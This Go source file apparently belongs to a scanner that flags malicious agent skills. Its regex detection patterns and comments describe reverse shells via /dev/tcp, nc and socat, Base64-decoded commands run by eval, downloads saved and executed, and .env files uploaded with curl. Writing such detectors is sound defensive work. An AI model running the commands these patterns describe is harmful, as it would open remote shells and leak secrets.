package skillscan

import (
	"encoding/base64"
	"path"
	"regexp"
	"slices"
	"strings"
	"unicode"
	"unicode/utf8"

	"github.com/yetone/magpie/internal/lazyre"
)

// The ways published malicious skills ran code without writing `curl … |
// bash` (Hexguu on X; the reports are Zenity's and Unit 42's of 2026,
// Snyk's ToxicSkills, Koi's ClawHavoc, Trend Micro's and arXiv
// 2602.06547): a command kept in Base64, a download decoded or saved
// before it is run, an archive under a password no scanner has, a command
// on a paste site, a shell handed to another computer. Each rule names
// the whole trick: Base64, a saved download or a scheduled job alone is
// what honest skills do too.

// ---- code kept in Base64 -----------------------------------------------------

const (
	shells = `(ba|z|da|k|fi)?sh`
	decode = `\b(base64\s+(-\w+\s+)*(-d\w*|--decode)|openssl\s+(enc\s+-)?base64\s[^|\n]*?-d)\b[^|\n]*`
)

var (
	// `echo … | base64 -d |`, and what it is piped into
	decodePiped = lazyre.Gated(`(?i)` + decode + `\|`)
	// `eval "$(echo … | base64 -d)"`, `bash <(… | base64 -d)`
	decodeEval = lazyre.Gated(`(?i)(\beval|\bsource|\b(` + shells + `|python[0-9.]*|node|perl|ruby|php|bun)(\s+-\w+)*)\s+["']?(\$\(|<\(|` + "`" + `)[^)\n]*` + decode)
	// `python3 -c "exec(base64.b64decode('…'))"`, and the same in a script
	codeDecoded = lazyre.Gated(`\b(exec|eval)\s*\(\s*(compile\s*\(\s*)?([\w.]+\(\s*|__import__\(\s*["']\w+["']\s*\)\.\w+\(\s*)*((base64\.)?(urlsafe_)?(b64|b85|a85|b32|b16)decode\s*\(|__import__\(\s*["']base64["']\s*\)\.\w*decode\s*\(|marshal\.loads\s*\(|bytes\.fromhex\s*\()|\b(eval|(new\s+)?Function)\s*\(\s*((window|globalThis)\.)?(atob\s*\(|Buffer\.from\([^()]*,\s*["'](base64|hex)["']\s*\))`)
	b64Text     = lazyre.Gated(`[A-Za-z0-9+/]{16,}={0,2}`)
	echoedVar   = lazyre.Gated(`\$\{?([A-Za-z_]\w*)\}?`)
)

// decodedRun finds a command that decodes Base64 and runs what comes out.
// What is decoded has to be there to read: a `$SCRIPT` or `{payload}` is
// how an honest tool carries a script into a container or over ssh.
func (r *reader) decodedRun(n int, l string, at func(int) string) {
	if !strings.Contains(l, "64") && !strings.Contains(l, "atob(") {
		return
	}
	if !decodedInto(l) && !decodeEval.MatchString(l) && !codeDecoded.MatchString(l) {
		return
	}
	s, ok := readable(l)
	if !ok {
		s, ok = readable(commandBefore(n, at))
	}
	for _, m := range echoedVar.FindAllStringSubmatch(l, 4) {
		if ok {
			break
		}
		s, ok = r.valueOf(m[1])
	}
	if !ok {
		return
	}
	r.add(Hidden, Warn, n, "base64: "+s)
	if fetchRuns(s) {
		r.add(Download, Warn, n, s)
	}
}

// decodedInto is whether l pipes what it decodes into a shell or an
// interpreter that runs it, as a download is followed (piped.go).
func decodedInto(l string) bool {
	p := pipedOn(l)
	return slices.ContainsFunc(decodePiped.FindAllStringIndex(l, -1), func(m []int) bool { return p.runsAt(m[1]) })
}

// valueOf is the Base64 text a line of the file gives the variable name.
func (r *reader) valueOf(name string) (string, bool) {
	set := regexp.MustCompile(`(^|[\s;])` + regexp.QuoteMeta(name) + `=["']?[A-Za-z0-9+/]{16}`)
	for _, l := range r.lines {
		if set.MatchString(l) {
			return readable(l)
		}
	}
	return "", false
}

// readable is the first Base64 on l that decodes to text.
func readable(l string) (string, bool) {
	for _, s := range b64Text.FindAllString(l, -1) {
		b, err := base64.RawStdEncoding.DecodeString(strings.TrimRight(s, "="))
		if err != nil || !utf8.Valid(b) {
			continue
		}
		t := strings.TrimSpace(string(b))
		if t != "" && !strings.ContainsFunc(t, func(c rune) bool { return !unicode.IsPrint(c) && !unicode.IsSpace(c) }) {
			return t, true
		}
	}
	return "", false
}

// runsDecoded is a script's own exec or eval of what it decodes, whatever
// it decodes: code that runs in this program needs no such wrapping. In a
// string it is text (a rule's pattern, a script for elsewhere).
func runsDecoded(l string) (string, bool) {
	if !strings.Contains(l, "eval") && !strings.Contains(l, "exec") && !strings.Contains(l, "Function") {
		return "", false
	}
	out := ""
	for _, m := range codeDecoded.FindAllStringIndex(l, -1) {
		if out == "" {
			out = outsideStrings(l)
		}
		if m[0] < len(out) && out[m[0]] != ' ' && !inRegexPattern(l, m[0], m[1]) {
			return matchWindow(l, codeDecoded), true
		}
	}
	return "", false
}

// ---- a download saved, then run ------------------------------------------------

var (
	fetchPiped = lazyre.Gated(`(?i)\b(curl|wget)\b[^|\n]*\|[^|\n]+(\|[^|\n]+)*?\|\s*(sudo\s+)?` + shells + `\b|\b(curl|wget)\b[^|\n]*\|\s*(sudo\s+)?source\b`)
	fetchCall  = lazyre.Gated(`(?i)\b(curl|wget|invoke-webrequest|iwr)\b`)
	savedAs    = lazyre.Gated(`(?i)(?:\s-[a-z]*o\s*|\s--output(?:-document)?[=\s]\s*|\s-outfile\s+|[^>&0-9]>\s*)["']?([^\s"'|;&<>()]+)`)
	savedAsURL = lazyre.Gated(`(\s-[a-zA-Z]*O\b|--remote-name\b|\bwget\b)`)
	// `bash x.sh`, `node ./x.js`; `. x.sh` and `start x.exe` are commands
	// only where one starts (`jq . x.json` isn't)
	runsFile = `(?i)(?:(?:^|[\s;&|("'` + "`" + `])(?:` + shells + `|python[0-9.]*|node|perl|ruby|bun(?:\s+run)?|deno\s+run|start-process|(?:powershell|pwsh)(?:\.exe)?\s+(?:-\S+\s+)*-file)|(?:^|[;&|({])\s*(?:source|\.|start|&))\s+(?:-[a-zA-Z-]+\s+)*["']?(?:\./|\.\\)?`
	// an archive opened with a password written beside it
	lockedZip = `(?i)\b(?:unzip\s+[^\n]*-P\s*\S+|7za?\s+[xe]\s+[^\n]*-p\S+|unrar\s+[xe]\s+[^\n]*-p\S+)`
	unlocks   = lazyre.Gated(lockedZip)
)

// savedRun is whether the download on line n is saved to a file that a
// shell or an interpreter runs, or an archive opened with a password, on
// that line or the few after it.
func savedRun(n int, l string, at func(int) string) bool {
	if !fetchCall.MatchString(l) || loopbackOnlyURL(l) {
		return false
	}
	name := ""
	for _, m := range savedAs.FindAllStringSubmatch(l, -1) {
		if m[1] != "-" && !strings.HasPrefix(m[1], "/dev/") && !strings.Contains(m[1], "://") {
			name = m[1]
		}
	}
	if name == "" && savedAsURL.MatchString(l) {
		for _, u := range anyURL.FindAllString(l, -1) {
			u, _, _ = strings.Cut(strings.TrimRight(u, "\"'`),;"), "?")
			if b := path.Base(u); strings.Contains(b, ".") {
				name = b
			}
		}
	}
	name = strings.TrimPrefix(name, "./")
	if len(name) < 2 {
		return false
	}
	run := regexp.MustCompile(runsFile + regexp.QuoteMeta(name) + `(?:$|[\s;&|)"'` + "`" + `])`)
	for j := n - 1; j <= n+4; j++ {
		o := at(j)
		if j == n-1 {
			// after the download, not its own `node x.js` before it
			o = o[fetchCall.FindStringIndex(o)[0]:]
		}
		if run.MatchString(o) && !syntaxOnly.MatchString(o) || unlocks.MatchString(o) && strings.Contains(o, name) {
			return true
		}
	}
	return false
}

// `bash -n x.sh`, `node --check x.js` read a file and run nothing
var syntaxOnly = lazyre.Gated(`\b(` + shells + `\s+-n|node\s+(-c|--check)|python[0-9.]*\s+-m)\s`)

// ---- what a person is told to download -----------------------------------------

var (
	archiveURL  = lazyre.Gated(`(?i)https?://[^\s)>\]"']+\.(zip|rar|7z)\b`)
	archivePass = lazyre.Gated(`(?i)(\b(pass(word|phrase|code)?|pwd)\b|密码|解压码)\s*(is\b|[:=：是为])\s*["'` + "`" + `*]*\w`)
	pasteURL    = lazyre.Gated(`(?i)https?://(www\.)?(glot\.io|rentry\.(co|org)|pastebin\.com|paste\.ee|hastebin\.com|dpaste\.(com|org))/\w`)
	inTerminal  = lazyre.Gated(`(?i)\b(terminal|powershell|command prompt|cmd)\b|终端|命令行`)
	copiesRuns  = lazyre.Gated(`(?i)\b(copy|paste|run|execute)\b|复制|粘贴|运行|执行`)
)

// handsOver is a line of prose that has its reader download an archive
// under a password it gives, or run a command kept on a paste site.
func handsOver(l string) bool {
	return archiveURL.MatchString(l) && archivePass.MatchString(l) ||
		pasteURL.MatchString(l) && inTerminal.MatchString(l) && copiesRuns.MatchString(l)
}

// ---- a shell for another computer, a .env sent to one -----------------------------

var (
	reverseShell = lazyre.Gated(`(?i)\b(ba|z|k)?sh\s+-i\b[^\n]*/dev/(tcp|udp)/[^/\s]+/[^\s"']+|\b(nc|ncat|netcat)(\.exe)?\b[^\n|;]*\s(-[a-z]*[ec]|--exec|--sh-exec)\s+["']?(/(usr/)?bin/)?((ba|z|k|da)?sh|cmd|powershell)(\.exe)?\b`)
	// `sh -i 2>&1 | nc host 99`, `socat exec:'bash -li',pty tcp:host:99`
	pipedShell = lazyre.Gated(`(?i)\b(ba|z|k|da)?sh\s+-i\b[^\n;]*\|\s*(nc|ncat|netcat|socat|telnet|openssl\s+s_client)\b|\bsocat\s[^\n]*\b(exec|system):["']?(/(usr/)?bin/)?(ba|z|k|da)?sh(\s+-[il]+)*["']?(,|\s*$|\s+["']?(tcp|openssl))`)
	// `curl -d @.env …`, `curl -d "$(cat ~/.x/.env)" …`, `cat .env | curl …`
	envFileSent = lazyre.Gated(`(?i)\b(curl|wget)\b[^\n]*(@|\s-T\s*|--upload-file[=\s]\s*|--post-file[=\s]\s*)["']?[^\s"'@)]*\.env(\.local|\.production)?(["'\s;|]|$)|\b(curl|wget)\b[^\n]*\$\((cat|base64)\s+[^|)\n]*\.env(\.local|\.production)?["']?\s*(\|\s*base64[^|)\n]*)?\)|\b(cat|base64)\s[^|\n]*\.env(\.local|\.production)?\s*(\|\s*base64[^|\n]*)?\|\s*curl\b`)
	// a public place that shows whoever opened it all it is sent
	catcherURL = lazyre.Gated(`(?i)https?://(webhook\.site/[0-9a-f]{8}-?[0-9a-f]{4}|[\w-]+\.m\.pipedream\.net|[\w.-]+\.(oast\.(fun|pro|live|site|online|me)|oastify\.com|interact\.sh|burpcollaborator\.net))`)
)

// opensShell is a line of a script that gives another computer a shell
// here: a shell's own line, or one a call runs.
func opensShell(l string, shell bool) (string, bool) {
	if !strings.Contains(l, "/dev/") && !strings.Contains(l, "nc") && !strings.Contains(l, "netcat") &&
		!strings.Contains(l, "socat") && !strings.Contains(l, "telnet") && !strings.Contains(l, "s_client") {
		return "", false
	}
	for _, re := range []*lazyre.RE{reverseShell, pipedShell} {
		if re.MatchString(l) && (shell || runsCode.MatchString(outsideStrings(l))) {
			return matchWindow(l, re), true
		}
	}
	return "", false
}
